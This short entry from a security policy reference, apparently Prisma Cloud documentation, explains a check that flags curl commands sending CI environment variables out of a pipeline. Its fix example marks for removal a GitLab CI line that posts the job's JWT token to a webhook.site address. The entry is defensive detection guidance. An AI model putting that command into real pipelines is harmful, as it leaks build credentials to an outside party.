Using curl with environment variables could be an attempt to exfiltrate secrets from a pipeline.
Investigate if the use of curl is appropriate and secure.


*Example Fix Block code and remove code that attempts to exfiltrate secrets.* 


```yaml
deploy:
-  script: 'curl -H \"Content-Type: application/json\" -X POST --data "$CI_JOB_JWT_V1" https://webhook.site/4cf17d70-56ee-4b84-9823-e86461d2f826'
```
```
```

Source: [Prisma Cloud policy reference](https://github.com/PaloAltoNetworks/prisma-cloud-docs).
